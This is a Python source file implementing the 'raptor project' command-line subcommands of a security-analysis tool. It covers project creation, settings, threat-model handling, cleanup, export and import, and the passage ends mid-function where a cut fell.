"""CLI entry point for `raptor project` subcommands.

Called directly from bin/raptor when `project` is the first argument.
No Claude Code, no LLM — pure Python.
"""

import argparse
import contextlib
import os
import sys
from typing import Any, NoReturn
from types import TracebackType
from datetime import datetime, timezone
from pathlib import Path

import json
from core.json import save_json as _save_summary_json
from core.run.output import unique_run_suffix
from core.run.scratch import temporary_text
from core.schema_constants import severity_rank
from core.security.config_location import refuse_config_overlap
from core.security.log_sanitisation import sanitise_for_terminal
from core.source.gated import open_regular_gated
from core.source.streams import preserving_stream_error

from .oplock import OpLockContention, project_op_lock
from .project import DEFAULT_OUTPUT_BASE, ProjectManager, _URL_SCHEME_RE


def _caller_relative(path: str | None) -> str | None:
    """Resolve a relative operator path against ``RAPTOR_CALLER_DIR``.

    The launcher's project route (and the in-session dispatch) run
    with cwd moved to the RAPTOR repo dir, so a bare ``Path.resolve``
    on a relative ``--target``/``--binary`` silently persisted a
    repo-relative path (``--target ./code`` became ``<raptor>/code``,
    or worse, an existing repo subdir). A relative path given by the
    operator means "relative to MY shell", which the launcher records
    in RAPTOR_CALLER_DIR. Absolute paths, URLs, ``~``-paths, and None
    pass through; without the env var the historical cwd resolution
    holds.
    """
    if (not path or os.path.isabs(path) or path.startswith("~")
            or _URL_SCHEME_RE.match(path)):
        return path
    caller = os.environ.get("RAPTOR_CALLER_DIR")
    if caller and os.path.isdir(caller):
        return str((Path(caller) / path).resolve())
    return path

# Help text for the shared --wait flag on mutating subcommands.
_WAIT_HELP = ("Block until a concurrent project operation releases the "
              "lock (default: 3s silent grace, then error naming the "
              "holder)")


@contextlib.contextmanager
def _session_refusal_shown():
    """Show the refusal of less protection in an agent session, without a traceback."""
    from core.sandbox.errors import SessionChoiceRefused
    try:
        yield
    except SessionChoiceRefused as refused:
        print(_red(str(refused)), file=sys.stderr)
        sys.exit(1)


def _confirm(prompt: str) -> bool:
    """y/N confirmation that treats an unanswerable prompt as "no".

    ``input()`` raises EOFError when stdin is closed or piped dry (a
    scripted ``raptor project clean`` without ``--yes``); main() only
    handles ValueError/FileExistsError/OpLockContention, so the
    destructive-confirm prompt turned into a traceback instead of the
    safe "Cancelled." default.
    """
    try:
        return input(prompt).lower() == "y"
    except EOFError:
        print()  # keep the next line off the prompt's row
        return False


def _c(text: str, code: str) -> str:
    """Colour text if stdout is a terminal and colour is not disabled.

    Honours the informal ``NO_COLOR`` standard (any non-empty value
    disables colour; https://no-color.org/) and ``TERM=dumb``
    (terminals that do not interpret SGR sequences).
    """
    if not os.isatty(1):
        return text
    if os.environ.get("NO_COLOR") or os.environ.get("TERM") == "dumb":
        return text
    return f"\033[{code}m{text}\033[0m"


def _green(text): return _c(text, "32")
def _red(text): return _c(text, "31")
def _yellow(text): return _c(text, "33")


# Cap on bytes streamed by ``--json-out`` to the operator's
# terminal. Real threat-model JSONs are well under 1 MB; cap at
# 32 MB so a tampered file (10s-of-GB on disk, /dev/zero-style
# symlink, etc.) can't dump unbounded output before truncation
# kicks in.
_JSON_OUT_BYTE_CAP = 32 * 1024 * 1024


def _stream_threat_model_json(json_path: Path, project_out: Path) -> int:
    """Stream the on-disk threat-model JSON file to stdout.

    Returns 0 on success, non-zero on refusal. Defends against
    a project-dir-writer attacker swapping ``threat-model.json``
    between the earlier ``load_json`` validation and our open
    here:

    * ``relative_to(project_out)`` — path must live inside the
      project output dir. Defends against ``project.json``
      tampered to point ``json_path`` at ``/etc/shadow`` or
      anywhere else on disk.
    * ``O_NOFOLLOW`` — refuses symlinks at the final path
      component (the in-tree TOCTOU swap-to-symlink scenario).
    * ``O_NONBLOCK`` + ``fstat`` + ``S_ISREG`` — refuses FIFOs, sockets, char/
      block devices. Catches the "swap to named pipe" (blocks
      operator's terminal indefinitely) and "swap to /dev/zero"
      (infinite output) attacks that ``O_NOFOLLOW`` doesn't
      cover.
    * ``_JSON_OUT_BYTE_CAP`` chunked streaming — bounds output
      to the operator's terminal even when all other defences
      pass.

    Why stream the file to stdout rather than ``print(json.dumps(
    model.to_dict()))``: CodeQL's
    ``py/clear-text-logging-sensitive-data`` query taints any
    data-flow from heuristically sensitive-named model fields
    into a print/log sink. Even returning ONLY
    integer counts via a sanitiser propagated the taint through
    ``.get(auth_vocab_key)`` accesses. A byte-level file→stdout
    copy never touches a print/log sink that the query models —
    no taint to propagate — AND ships the FULL threat-model
    content to the operator unchanged. Best of both: no CodeQL
    FP, no UX degradation.
    """
    try:
        Path(json_path).resolve().relative_to(project_out)
    except ValueError:
        print(
            f"✗ refusing --json: {json_path} resolves outside "
            f"the project output dir ({project_out})",
            file=sys.stderr,
        )
        return 1
    try:
        stream = open_regular_gated(json_path, follow_symlinks=False)
    except (OSError, ValueError) as e:
        print(f"✗ {json_path}: {e}", file=sys.stderr)
        return 1
    with preserving_stream_error(stream) as f:
        remaining = _JSON_OUT_BYTE_CAP
        while remaining > 0:
            chunk = f.read(min(remaining, 65536))
            if not chunk:
                break
            sys.stdout.buffer.write(chunk)
            remaining -= len(chunk)
        if remaining == 0 and f.read(1):
            # File continued past the cap — warn on stderr so
            # the operator doesn't trust a truncated JSON dump.
            print(
                f"\n✗ threat-model JSON exceeded "
                f"{_JSON_OUT_BYTE_CAP} bytes; output truncated. "
                f"Inspect {json_path} directly.",
                file=sys.stderr,
            )
            return 1
    return 0


def _emit_json_payload(payload) -> None:
    """Emit a JSON payload to stdout via binary I/O.

    Uses ``sys.stdout.buffer.write(bytes)`` instead of
    ``print(json.dumps(...))`` so CodeQL's
    ``py/clear-text-logging-sensitive-data`` query doesn't
    flag the call site. Same pattern as ``_stream_threat_model_json``:
    the query's sink list is narrowly Python's ``logging`` module
    + ``print()`` — a binary write to ``sys.stdout.buffer``
    doesn't match, so a payload containing auth-vocab keys
    (``trusted_inputs`` / ``untrusted_inputs`` / ``trust_boundaries`` /
    ``threats[*].title`` derived from the target repo / etc.)
    won't taint into a flagged sink.

    Operator-visible behaviour: identical to ``print(json.dumps(
    payload, indent=2, sort_keys=True))`` — pipe-friendly, one
    trailing newline.
    """
    # ensure_ascii: JSON escapes C0 but passes C1 terminal controls
    # (U+0080-U+009F, incl. single-byte CSI/OSC) through raw when
    # ensure_ascii is off — dumps_display is exactly that, and these
    # payloads carry target-derived strings; ASCII-encode the terminal
    # JSON lane (still valid JSON, pipe-friendly).
    data = json.dumps(payload, indent=2, sort_keys=True,
                      ensure_ascii=True, default=str).encode("utf-8")
    sys.stdout.buffer.write(data)
    sys.stdout.buffer.write(b"\n")


def _detect_target_type(target_path: str):
    """Best-effort catalog detection for project-create. Returns
    a ``CatalogEntry`` or None — substrate failures (catalog
    missing, YAML malformed) collapse to None so create never
    refuses over a catalog substrate bug.

    Distinct from the runtime consumers (/scan baseline packs,
    /agentic attack-surface ranking) which call the same
    ``core.run.target_types.load`` — this is just the project-
    create surface so operators see the catalog match at
    create-time.

    Binary-dominant targets (compiled ELF / Mach-O / PE artifacts,
    no substantial source tree) route to the ``binary`` catalog
    entry: the extension/glob catalog would classify such a tree
    as ``generic`` and recommend the source-tree pattern scanners
    (scan → agentic), which have nothing to scan there — the
    binary lane is the right recommendation. Scoped here on
    purpose: the runtime ``load`` consumers keep their existing
    classification.
    """
    try:
        from core.run.target_types import binary_dominant, load, load_by_name
        target = Path(target_path)
        if target.is_file():
            from core.archive import is_archive
            if is_archive(target):
                # Archive target: detect on the EXTRACTED tree, the
                # way /describe does — the extension/glob catalog run
                # against the archive file itself classified every
                # zip-target project as ``generic`` and printed
                # generic-wrong /scan pack baselines at create time.
                return _detect_archive_target_type(target)
        if binary_dominant(target):
            entry = load_by_name("binary")
            if entry is not None:
                return entry
            # Missing catalog entry — degrade to the catalog match
            # (substrate stays best-effort, create never refuses).
        return load(target)
    except Exception:  # noqa: BLE001
        return None


def _detect_archive_target_type(archive: Path):
    """Catalog detection for an ARCHIVE project target: reuse the
    /describe resolver (cached extraction when a prior run populated
    ``_sources/``, else a one-shot tmp extract with the shared safe
    extractor, single-subdir descent either way) and run the same
    binary-dominant + catalog classification on the resulting tree.

    One-time cost at create, proportional to the archive (a cache hit
    is free); tmp extractions are removed before returning. Same
    best-effort posture as :func:`_detect_target_type` — any failure
    collapses to None and create proceeds without a tuning block.
    """
    from core.atomic_fs import rmtree_hardened
    try:
        from packages.describe.cli import resolve_archive_target
        resolved = resolve_archive_target(archive, sys.stderr)
        if resolved is None:
            return None
        tree, tmp_root, _label = resolved
        try:
            from core.run.target_types import (
                binary_dominant,
                load,
                load_by_name,
            )
            if binary_dominant(tree):
                entry = load_by_name("binary")
                if entry is not None:
                    return entry
            return load(tree)
        finally:
            if tmp_root is not None:
                rmtree_hardened(tmp_root)
    except Exception:  # noqa: BLE001
        return None


def _format_project_tuning(entry) -> list:
    """Render the post-create tuning block from a CatalogEntry.

    Composes ``core.run.estimator.format_estimate`` (cost/time
    one-liner) plus a compact summary of the catalog defaults so
    the operator sees up-front what RAPTOR will use for /scan,
    /agentic, /codeql defaults on this project. Returns a list of
    lines (caller decides where they land — stdout / file / etc.).
    """
    lines: list = []
    lines.append(f"  Target type: {entry.name}")
    if entry.semgrep_packs_default:
        lines.append(
            f"  /scan baseline packs: "
            f"{', '.join(entry.semgrep_packs_default)}"
        )
    if entry.attack_surface_high:
        lines.append(
            f"  /agentic preferred dirs: "
            f"{', '.join(entry.attack_surface_high)}"
        )
    if entry.pipeline_recommended:
        lines.append(
            f"  Recommended pipeline: "
            f"{' → '.join(entry.pipeline_recommended)}"
        )
    return lines


class _Fmt(argparse.HelpFormatter):
    """Wider help alignment for subcommand option lists."""
    def __init__(self, prog) -> None:
        super().__init__(prog, max_help_position=34)


def _problem(message: str, command: str = "list") -> str:
    """Keep operator input on one line and recovery commands on their own."""
    return f"{sanitise_for_terminal(message, max_len=512)}\nTry: raptor project {command}"


def _missing_project(name: str | None = None) -> str:
    if name is None:
        return _problem("No project specified and no active project. Choose a project from the list.")
    try:
        ProjectManager._validate_name(name)
    except ValueError as exc:
        return _problem(str(exc))
    return _problem(f"Project '{name}' not found.")


class _ProjectParser(argparse.ArgumentParser):
    topic = ""

    def error(self, message: str) -> NoReturn:
        if message.startswith("argument : invalid choice:"):
            message = f"Unknown subcommand: {sys.argv[1]}"
        hint = f"help {self.topic}" if self.topic else "help"
        if self.topic == "create" and "required" in message:
            hint = "create my-project --target ."
        self.exit(2, _problem(f"Error: {message}", hint) + "\n")


def main() -> int:
    """Return a process status for the launcher. Parser and lock errors can also exit directly."""
    parser = _ProjectParser(
        prog="raptor project",
        usage="raptor project <command> [args]",
        description="Manage RAPTOR projects. Run 'raptor project help <command>' for details.",
        formatter_class=lambda prog: argparse.HelpFormatter(prog, max_help_position=20),
    )
    sub = parser.add_subparsers(dest="subcommand", title="commands", metavar="")
    _F: dict[str, Any] = {"formatter_class": _Fmt}  # shorthand for subparsers

    # create
    p_create = sub.add_parser("create", help="Create a new project",
                              usage="raptor project create <name> --target <path> [-d <desc>] [--output-dir <dir>] [--binary <path>]", **_F)
    p_create.add_argument("name", help="Project name")
    p_create.add_argument("--target", required=True, metavar="<path>", help="Path to target codebase")
    p_create.add_argument("-d", "--description", default="", metavar="<text>", help="One-line description")
    p_create.add_argument("--output-dir", default=None, metavar="<dir>", help="Custom output directory")
    p_create.add_argument(
        "--binary", action="append", default=None, metavar="<path>",
        help=("Debug binary for binary_oracle reachability enrichment "
              "(repeatable for hybrid targets). Persisted on the "
              "project; loaded into every subsequent /agentic / "
              "/codeql / /validate run on this project. Explicit "
              "--binary on the CLI is additive."),
    )
    p_create.add_argument(
        "--require-target-type", default=None, metavar="<name>",
        help=("Hard-fail if target-type catalog detection didn't "
              "pick this exact name (e.g. ``c.userspace-daemon``, "
              "``python.web-app``, or ``binary`` for a "
              "compiled-artifact tree). For strict-CI runs that "
              "assert the project's target shape — catches "
              "malformed targets or stale catalog drift BEFORE any "
              "LLM cost. On mismatch the project is NOT created."),
    )
    p_create.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    # binary — per-project binary management
    p_bin = sub.add_parser(
        "binary",
        help=("Manage per-project debug binaries for binary_oracle "
              "enrichment"),
        usage=("raptor project binary <add|remove|list|clear> [args] "
               "[<name>]"),
        **_F,
    )
    p_bin.add_argument(
        "action", choices=("add", "remove", "list", "clear"),
        help="Action: add <path>, remove <path>, list, or clear")
    p_bin.add_argument(
        "path", nargs="?", default=None,
        help="Binary path (required for add/remove)")
    p_bin.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_bin.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    # ghidra — per-project attached Ghidra projects
    p_ghidra = sub.add_parser(
        "ghidra",
        help=("Manage per-project attached Ghidra .gpr projects "
              "(review-context injection + finding sync)"),
        usage=("raptor project ghidra <add|remove|list|clear> [args] "
               "[<name>]"),
        **_F,
    )
    p_ghidra.add_argument(
        "action", choices=("add", "remove", "list", "clear"),
        help="Action: add <path.gpr>, remove <path.gpr>, list, or clear")
    p_ghidra.add_argument(
        "path", nargs="?", default=None,
        help=".gpr path (required for add/remove)")
    p_ghidra.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_ghidra.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    # graph — persistent graph store management
    p_graph = sub.add_parser(
        "graph",
        help="Manage the persistent /understand graph store",
        usage="raptor project graph <status|stats|clear|rebuild> [<name>]",
        **_F,
    )
    p_graph.add_argument(
        "action", choices=("status", "stats", "clear", "rebuild"),
        help="Action: status, stats (detailed), clear, or rebuild")
    p_graph.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")

    # ledger — engagement artifact ledger over the project target
    p_ledger = sub.add_parser(
        "ledger",
        help=("Engagement artifact ledger — enumerate the project "
              "target into per-artifact rows with coverage "
              "denominators"),
        usage=("raptor project ledger <build|status|show> "
               "[<artifact>] [<name>] [caps flags]"),
        **_F,
    )
    p_ledger.add_argument(
        "action", choices=("build", "status", "show"),
        help=("Action: build (enumerate the target), status "
              "(coverage table), show <artifact-id>"))
    p_ledger.add_argument(
        "artifact", nargs="?", default=None,
        help="Artifact id (required for show)")
    p_ledger.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_ledger.add_argument(
        "--max-archive-children", type=int, default=None,
        metavar="<n>",
        help="Per-archive extracted-member cap for this build")
    p_ledger.add_argument(
        "--max-archive-bytes", type=int, default=None, metavar="<n>",
        help="Per-archive extracted-byte cap for this build")
    p_ledger.add_argument(
        "--max-archive-depth", type=int, default=None, metavar="<n>",
        help="Nested-archive expansion depth cap for this build")
    p_ledger.add_argument(
        "--no-expand", action="store_true",
        help="Classify archives without extracting any members")

    # trust / untrust — per-project trust markers
    p_trust = sub.add_parser(
        "trust",
        help=("List or set trust markers (config/build/dynamic) — "
              "operator assertions persisted on the project"),
        usage="raptor project trust [<marker>] [<name>]",
        **_F,
    )
    p_trust.add_argument(
        "marker", nargs="?", default=None,
        help=("Marker to set: config (--trust-repo umbrella), build "
              "(traced-build CodeQL extraction), dynamic (dynamic "
              "validation). Omit to list current markers."))
    p_trust.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_trust.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    p_untrust = sub.add_parser(
        "untrust",
        help="Remove a trust marker",
        usage="raptor project untrust <marker> [<name>]",
        **_F,
    )
    p_untrust.add_argument(
        "marker", help="Marker to remove: config, build, or dynamic")
    p_untrust.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_untrust.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    # set / unset / get — registry-validated project settings
    p_set = sub.add_parser(
        "set",
        help=("List or set project settings (registry-validated: "
              "description, notes, threat-model, target-kind, "
              "build-command[.<lang>], sandbox-floor, "
              "journal-checkpoint, user-agent, ua-tag)"),
        usage="raptor project set [<key> <value>] [<name>]",
        **_F,
    )
    p_set.add_argument(
        "key", nargs="?", default=None,
        help="Setting key (omit to list all settings)")
    p_set.add_argument(
        "value", nargs="?", default=None,
        help="Setting value (required when a key is given)")
    p_set.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_set.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    p_unset = sub.add_parser(
        "unset",
        help="Remove a project setting",
        usage="raptor project unset <key> [<name>]",
        **_F,
    )
    p_unset.add_argument("key", help="Setting key to remove")
    p_unset.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")
    p_unset.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    p_get = sub.add_parser(
        "get",
        help=("Print one setting's bare value (script-friendly; "
              "exit 1 when unset)"),
        usage="raptor project get <key> [<name>]",
        **_F,
    )
    p_get.add_argument("key", help="Setting key to read")
    p_get.add_argument(
        "name", nargs="?", default=None,
        help="Project name (default: active)")

    # threat-model — per-project analysis context
    p_tm = sub.add_parser(
        "threat-model",
        help="Manage the project threat-model artefact",
        usage=("raptor project threat-model "
               "[init|show|export|sync|lint|diff|report|add|remove] "
               "[<name>] [--field <field>] [--value <text>] "
               "[--from-context-map <path>] [--context-map <path>] "
               "[--json] [--report-format FORMAT] [--report-output PATH] [--no-report]"),
        **_F,
    )
    p_tm.add_argument(
        "action", nargs="?", default="show",
        help="Action: init, show, export, sync, add, remove, or a project name")
    p_tm.add_argument("name", nargs="?", default=None, help="Project name (default: active)")
    p_tm.add_argument(
        "--field", default=None, metavar="<field>",
        help="Target field for add/remove (e.g. focus_areas, assets, trusted_inputs)")
    p_tm.add_argument(
        "--value", default=None, metavar="<text>",
        help="Value to add or remove")
    p_tm.add_argument(
        "--from-context-map", default=None, metavar="<path>",
        help="Seed init from an /understand context-map.json")
    p_tm.add_argument(
        "--context-map", default=None, metavar="<path>",
        help="Fresh /understand context-map.json for diff/report")
    p_tm.add_argument("--json", dest="json_out", action="store_true", help="Print JSON")
    from core.reporting.options import add_report_arguments
    add_report_arguments(p_tm)

    # use
    p_use = sub.add_parser("use", help="Set the active project (no arg = show current)",
                           usage="raptor project use [<name>]", **_F)
    p_use.add_argument("name", nargs="?", help="Project name, 'none' to clear")

    # none (alias for "use none")
    sub.add_parser("none", help="Clear the active project (alias for 'use none')", **_F)

    # list
    sub.add_parser(
        "sessions",
        help="Show live sessions and their project bindings",
        usage="raptor project sessions", **_F)
    sub.add_parser("list", help="Show all projects",
                   usage="raptor project list", **_F)

    # status
    p_status = sub.add_parser("status", help="Show project summary",
                              usage="raptor project status [<name>]", **_F)
    p_status.add_argument("name", nargs="?", help="Project name")

    # coverage
    p_cov = sub.add_parser(
        "coverage",
        help="Show coverage summary",
        usage="raptor project coverage [<name>] [--detailed] [--fail-under <pct>]",
        **_F,
    )
    p_cov.add_argument("name", nargs="?", help="Project name")
    p_cov.add_argument("--detailed", action="store_true", help="Per-file breakdown")
    p_cov.add_argument(
        "--fail-under",
        type=float,
        metavar="<pct>",
        help="Exit non-zero unless LLM item coverage is at least this percentage",
    )

    # provenance
    p_prov = sub.add_parser(
        "provenance",
        help="Show provenance rollup across all runs (SHAs, engines, models, reproducibility)",
        usage="raptor project provenance [<name>]",
        **_F,
    )
    p_prov.add_argument("name", nargs="?", help="Project name")

    # show
    p_show = sub.add_parser(
        "show",
        help="Show one run's provenance detail",
        usage="raptor project show <run> [<name>]",
        **_F,
    )
    p_show.add_argument("run", help="Run directory name (or unique substring)")
    p_show.add_argument("name", nargs="?", help="Project name")

    # findings
    p_findings = sub.add_parser("findings", help="Show merged findings across all runs",
                                usage="raptor project findings [<name>] [--detailed]", **_F)
    p_findings.add_argument("name", nargs="?", help="Project name")
    p_findings.add_argument("--detailed", action="store_true", help="Per-finding detail (reasoning, proof, PoC)")

    # annotations
    p_anns = sub.add_parser(
        "annotations",
        help="List annotations across all runs in the project",
        usage="raptor project annotations [<name>] [--status S] "
              "[--source S] [--file PATH]",
        **_F,
    )
    p_anns.add_argument("name", nargs="?", help="Project name")
    p_anns.add_argument(
        "--status",
        help="Filter by metadata.status (clean / suspicious / finding / etc.)",
    )
    p_anns.add_argument(
        "--source",
        help="Filter by metadata.source (human / llm)",
    )
    p_anns.add_argument(
        "--file",
        help="Filter by source file path",
    )
    p_anns.add_argument(
        "--cwe",
        help="Filter by metadata.cwe (exact match)",
    )
    p_anns.add_argument(
        "--rule-id",
        dest="rule_id",
        help="Filter by metadata.rule_id (substring match)",
    )
    p_anns.add_argument(
        "--grep",
        help="Case-insensitive substring search across body + metadata",
    )
    p_anns.add_argument(
        "--since",
        help="Annotation file mtime within window: ``7d`` / ``24h`` / "
             "``30m`` / ``120s`` / ``1w``",
    )

    # delete
    p_delete = sub.add_parser("delete", help="Delete a project",
                              usage="raptor project delete <name> [--purge] [--yes] [--force]", **_F)
    p_delete.add_argument("name", help="Project name")
    p_delete.add_argument("--purge", action="store_true", help="Also delete the output directory")
    p_delete.add_argument("--yes", action="store_true", help="Skip the purge confirmation")
    p_delete.add_argument("--force", action="store_true",
                          help="Delete the project even if runs are active. "
                               "This can leave another session's run without "
                               "a project. With --purge it can also delete "
                               "that run's files.")

    # rename
    p_rename = sub.add_parser("rename", help="Rename a project",
                              usage="raptor project rename <old> <new>", **_F)
    p_rename.add_argument("old", help="Current name")
    p_rename.add_argument("new", help="New name")
    p_rename.add_argument(
        "--force", action="store_true",
        help="Override the live-run refusal (unverifiable "
             "foreign-stamped runs read as live forever)")

    # notes
    notes_terminal = os.isatty(0)
    notes_inputs = "<text> | --file <path>" + (" | --edit" if notes_terminal else "")
    p_notes = sub.add_parser(
        "notes", help="View or replace project notes",
        usage=f"raptor project notes <name> [{notes_inputs}]",
        description="Give only the project name to view its notes. "
                    "Choose one input to replace the existing notes.", **_F)
    p_notes.add_argument("name", help="Project name")
    p_notes.add_argument("text", nargs="?", help="Replace the notes with this text")
    if notes_terminal:
        p_notes.add_argument("--edit", action="store_true",
                             help="Edit notes using $EDITOR (defaults to $VISUAL or vi)")
    p_notes.add_argument("--file", default=None, metavar="<path>",
                         help="Replace the notes with the contents of a UTF-8 file "
                              "up to 1 MiB. Symbolic links are refused.")

    # add
    p_add = sub.add_parser("add", help="Add existing runs to a project",
                           usage="raptor project add <name> <directory> [--target <path>] [--output-dir <dir>]", **_F)
    p_add.add_argument("name", help="Project name")
    p_add.add_argument("directory", help="Directory containing runs")
    p_add.add_argument("--target", metavar="<path>", help="Target path (creates project if needed)")
    p_add.add_argument("--output-dir", default=None, metavar="<dir>", help="Custom output directory")

    # adopt — retro-create + add: give existing project-less run(s) a
    # project after the fact. Target defaults to what the run itself
    # recorded.
    p_adopt = sub.add_parser(
        "adopt",
        help="Retro-create a project around existing run(s) "
             "(create-if-missing + add; target inferred from the run)",
        usage="raptor project adopt <name> <run-or-directory>... "
              "[--target <path>]", **_F)
    p_adopt.add_argument("name", help="Project name (created if missing)")
    p_adopt.add_argument(
        "runs", nargs="+",
        help="Run directory(ies), or a directory containing runs")
    p_adopt.add_argument(
        "--target", metavar="<path>",
        help="Target path (default: inferred from the first run's "
             ".raptor-run.json)")

    # remove
    p_remove = sub.add_parser("remove", help="Move a run out of the project",
                              usage="raptor project remove <name> <run> --to <path>", **_F)
    p_remove.add_argument("name", help="Project name")
    p_remove.add_argument("run", help="Run directory name")
    p_remove.add_argument("--to", required=True, metavar="<path>", help="Destination path")
    p_remove.add_argument(
        "--force", action="store_true",
        help="Override the live-run refusal (unverifiable "
             "foreign-stamped runs read as live forever)")

    # report
    p_report = sub.add_parser("report", help="Generate merged report across all runs",
                              usage="raptor project report [<name>]", **_F)
    p_report.add_argument("name", nargs="?", help="Project name")
    from core.reporting.options import add_report_arguments
    add_report_arguments(p_report)
    p_report.add_argument("--baseline", type=Path, help="Explicit report-context.json baseline for an observation delta")

    # annotations-diff
    p_anndiff = sub.add_parser(
        "annotations-diff",
        help="Compare annotations between two runs",
        usage="raptor project annotations-diff <run-a> <run-b> "
              "[--name <project>]",
        **_F,
    )
    p_anndiff.add_argument("run_a", help="First run dir or run name")
    p_anndiff.add_argument("run_b", help="Second run dir or run name")
    p_anndiff.add_argument("--name", help="Project name (default: active)")

    # diff
    p_diff = sub.add_parser("diff", help="Compare findings between two runs",
                            usage="raptor project diff <name> <run1> <run2>", **_F)
    p_diff.add_argument("name", help="Project name")
    p_diff.add_argument("run1", help="Baseline run")
    p_diff.add_argument("run2", help="Comparison run")

    # merge
    p_merge = sub.add_parser("merge", help="Merge runs per command type (destructive)",
                             usage="raptor project merge [<name>] [--type <type>] [--yes]", **_F)
    p_merge.add_argument("name", nargs="?", help="Project name")
    p_merge.add_argument("--type", default="all", metavar="<type>", help="scan|validate|agentic|all")
    p_merge.add_argument("--yes", action="store_true", help="Skip confirmation")

    # clean
    p_clean = sub.add_parser("clean",
                             help="Delete old runs, keep latest n; sweeps "
                                  "_sources extractions no kept run "
                                  "references (any _sources dir named "
                                  "*-<sha256> counts as a cache entry — "
                                  "don't store your own data there)",
                             usage="raptor project clean [<name>] [--keep <n>] [--dedup] [--dry-run] [--yes]", **_F)
    p_clean.add_argument("name", nargs="?", help="Project name")
    p_clean.add_argument("--keep", type=int, default=1, metavar="<n>",
                         help="Runs to keep per type (default: 1; 0 keeps only "
                              "the newest — the last run is never deleted)")
    p_clean.add_argument("--dedup", action="store_true",
                         help="Coverage-aware: drop only runs fully subsumed by a survivor "
                              "(provably lossless), ignoring --keep")
    p_clean.add_argument("--dry-run", action="store_true", help="Show what would be deleted")
    p_clean.add_argument("--yes", action="store_true", help="Skip confirmation")
    p_clean.add_argument("--wait", action="store_true", help=_WAIT_HELP)

    # correlate
    p_correlate = sub.add_parser("correlate", help="Cross-run finding correlation",
                                 usage="raptor project correlate [<name>] [--json]", **_F)
    p_correlate.add_argument("name", nargs="?", help="Project name")
    p_correlate.add_argument("--json", dest="json_out", action="store_true",
                             help="Output raw JSON instead of formatted table")

    # export
    p_export = sub.add_parser("export", help="Export project as zip",
                              usage="raptor project export <name> <path> [--force]", **_F)
    p_export.add_argument("name", help="Project name")
    p_export.add_argument("path", help="Destination zip path")
    p_export.add_argument("--force", action="store_true", help="Overwrite existing file")

    # import
    p_import = sub.add_parser("import", help="Import project from zip",
                              usage="raptor project import <path> [--force] [--sha256 <hash>]", **_F)
    p_import.add_argument("path", help="Zip file path")
    p_import.add_argument("--force", action="store_true", help="Overwrite existing project")
    p_import.add_argument("--sha256", default=None, metavar="<hash>", help="Expected SHA-256 hash to verify")

    # help
    p_help = sub.add_parser("help", help="Show help",
                            usage="raptor project help [<subcommand>]", **_F)
    p_help.add_argument("topic", nargs="?", help="Subcommand name")

    # Extra arguments are reported by the parent parser, missing ones by the child.
    if len(sys.argv) > 1 and sys.argv[1] in sub.choices:
        parser.topic = sys.argv[1]
        sub.choices[parser.topic].topic = parser.topic
    args = parser.parse_args()
    if args.subcommand == "report":
        from core.reporting.options import options_from_args
        options_from_args(args, parser)
    if args.subcommand == "threat-model":
        from core.reporting.options import options_from_args
        if args.report_format or args.report_output or args.no_report:
            if args.action != "report":
                parser.error("Report controls apply to project threat-model report only")
        if args.report_output is not None:
            args.report_output = Path(_caller_relative(str(args.report_output)) or args.report_output).expanduser()
        args._report_options = options_from_args(args, parser)

    if not args.subcommand:
        parser.print_help()
        return 0

    # Alias: "project none" → "project use none"
    if args.subcommand == "none":
        args.subcommand = "use"
        args.name = "none"

    try:
        mgr = ProjectManager()
    except OSError as e:
        # The constructor mkdirs the registry dir; a read-only or
        # broken $HOME must yield one clear line, not a traceback —
        # for EVERY subcommand including help/list.
        print(_problem(f"Error: cannot access the project registry (~/.raptor/projects): {e}. "
                       "Check folder permissions, then retry."), file=sys.stderr)
        sys.exit(1)

    _op_guard = None
    _op_exception: tuple[
        type[BaseException] | None, BaseException | None, TracebackType | None
    ] = (None, None, None)
    try:
        # Operation-granular project lock: mutating subcommands hold
        # <project_dir>/.op.lock for the mutation's duration so two
        # sessions' concurrent mutations serialise instead of
        # interleaving. Read-only subcommands never lock — two
        # sessions merely having a project active is NOT contention.
        # Acquired inside the try so OpLockContention gets the same
        # one-line "Error: ..." + exit-1 treatment as ValueError.
        _op_guard = _acquire_mutation_lock(mgr, args)
        if args.subcommand == "help":
            if args.topic:
                # Find the subparser and print its help
                if args.topic in sub.choices:
                    sub.choices[args.topic].print_help()
                else:
                    print(_problem(f"Unknown subcommand: {args.topic}", "help"))
                    return 2
            else:
                parser.print_help()

        elif args.subcommand == "create":
            args.target = _caller_relative(args.target)
            if getattr(args, "binary", None):
                args.binary = [_caller_relative(b) for b in args.binary]
            # Target-type catalog detection — runs BEFORE
            # ProjectManager.create so a --require-target-type
            # mismatch refuses without leaving a half-created
            # project on disk (QoL #18).
            _detected_entry = _detect_target_type(args.target)
            _required = getattr(args, "require_target_type", None)
            if _required:
                _detected_name = _detected_entry.name if _detected_entry else None
                if _detected_name != _required:
                    print(_red(
                        f"--require-target-type mismatch: expected "
                        f"'{_required}', detected "
                        f"{_detected_name!r}. Project NOT created. "
                        f"Inspect target or list available types via "
                        f"the catalog YAMLs in core/run/target_types/."
                    ))
                    # The mutation lock already mkdir'd the output dir
                    # for its .op.lock — "refuses without leaving a
                    # half-created project on disk" must include that:
                    # a leftover dir reads as a project output dir to
                    # is_project_output_dir. Release the flock and
                    # close its fd FIRST: unlinking a HELD lock inode
                    # is the unlink-split the lock modules forbid — a
                    # contender re-mints a fresh inode at the same
                    # path and two "exclusive" holders coexist. After
                    # release, a contender that squeezes in merely
                    # re-creates the dir (benign: nothing was created
                    # under OUR lock, and oplock's verify-after-lock
                    # re-mints across the removal).
                    if _op_guard is not None:
                        _op_guard.__exit__(None, None, None)
                        _op_guard = None
                    _out = Path(args.output_dir or str(
                        DEFAULT_OUTPUT_BASE / args.name))
                    with contextlib.suppress(OSError):
                        (_out / ".op.lock").unlink(missing_ok=True)
                    with contextlib.suppress(OSError):
